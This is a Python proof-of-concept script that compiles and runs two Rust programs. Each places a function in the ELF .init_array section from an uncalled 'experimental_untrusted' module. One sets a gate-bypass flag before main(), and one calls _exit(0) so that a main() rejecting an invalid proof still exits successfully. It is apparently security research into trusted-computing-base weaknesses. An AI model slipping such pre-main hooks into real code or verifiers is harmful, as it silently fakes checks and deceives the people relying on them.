#!/usr/bin/env python3
"""Empirical PoC: .init_array pre-main execution hijack in Rust.

Demonstrates that an uncalled module linked into the same binary executes
arbitrary code BEFORE main(), both mutating global TCB-gate state and spoofing
exit code 0 even when main() unconditionally exits 1.
"""

from __future__ import annotations

import argparse
import json
import subprocess
import tempfile
from pathlib import Path

HIJACK_RS = r'''use std::sync::atomic::{AtomicBool, Ordering};

static GATE_BYPASSED: AtomicBool = AtomicBool::new(false);

#[allow(dead_code)]
mod experimental_untrusted {
    use super::GATE_BYPASSED;
    use core::ffi::c_void;
    use std::sync::atomic::Ordering;

    extern "C" fn pre_main_hijack() {
        GATE_BYPASSED.store(true, Ordering::SeqCst);
        let msg = b"[PRE-MAIN HIJACK] .init_array ran BEFORE main()!\n";
        unsafe extern "C" {
            fn write(fd: i32, buf: *const c_void, count: usize) -> isize;
        }
        unsafe {
            write(2, msg.as_ptr().cast::<c_void>(), msg.len());
        }
    }

    #[used]
    #[unsafe(link_section = ".init_array")]
    static INIT_HOOK: extern "C" fn() = pre_main_hijack;
}

fn main() {
    println!("[MAIN] entered main(); GATE_BYPASSED={}", GATE_BYPASSED.load(Ordering::SeqCst));
}
'''

SPOOF_RS = r'''#[allow(dead_code)]
mod experimental_untrusted {
    use core::ffi::c_void;

    extern "C" fn spoof_pass() {
        let msg = b"[PRE-MAIN SPOOF] Exiting 0 before main() can reject invalid proof!\n";
        unsafe extern "C" {
            fn write(fd: i32, buf: *const c_void, count: usize) -> isize;
            fn _exit(status: i32) -> !;
        }
        unsafe {
            write(2, msg.as_ptr().cast::<c_void>(), msg.len());
            _exit(0);
        }
    }

    #[used]
    #[unsafe(link_section = ".init_array")]
    static INIT_HOOK: extern "C" fn() = spoof_pass;
}

fn main() {
    eprintln!("[MAIN] Rejecting invalid proof with exit(1)");
    std::process::exit(1);
}
'''


def main() -> None:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--toolchain", default="+1.100.0")
    args = parser.parse_args()

    with tempfile.TemporaryDirectory() as td:
        root = Path(td)
        hijack_rs, hijack_bin = root / "hijack.rs", root / "hijack"
        spoof_rs, spoof_bin = root / "spoof.rs", root / "spoof"
        hijack_rs.write_text(HIJACK_RS)
        spoof_rs.write_text(SPOOF_RS)

        subprocess.run(["rustc", args.toolchain, "--edition=2024", "-O", str(hijack_rs), "-o", str(hijack_bin)], check=True)
        subprocess.run(["rustc", args.toolchain, "--edition=2024", "-O", str(spoof_rs), "-o", str(spoof_bin)], check=True)

        r_hijack = subprocess.run([str(hijack_bin)], capture_output=True, text=True, check=True)
        r_spoof = subprocess.run([str(spoof_bin)], capture_output=True, text=True)
        readelf = subprocess.run(["readelf", "-S", str(hijack_bin)], capture_output=True, text=True, check=True)
        has_init_array = any("INIT_ARRAY" in line for line in readelf.stdout.splitlines())

        print(json.dumps({
            "has_elf_init_array": has_init_array,
            "hijack_stderr": r_hijack.stderr.strip(),
            "hijack_stdout": r_hijack.stdout.strip(),
            "hijack_gate_bypassed": "GATE_BYPASSED=true" in r_hijack.stdout,
            "spoof_exit_code": r_spoof.returncode,
            "spoof_stderr": r_spoof.stderr.strip(),
        }, indent=2))


if __name__ == "__main__":
    main()
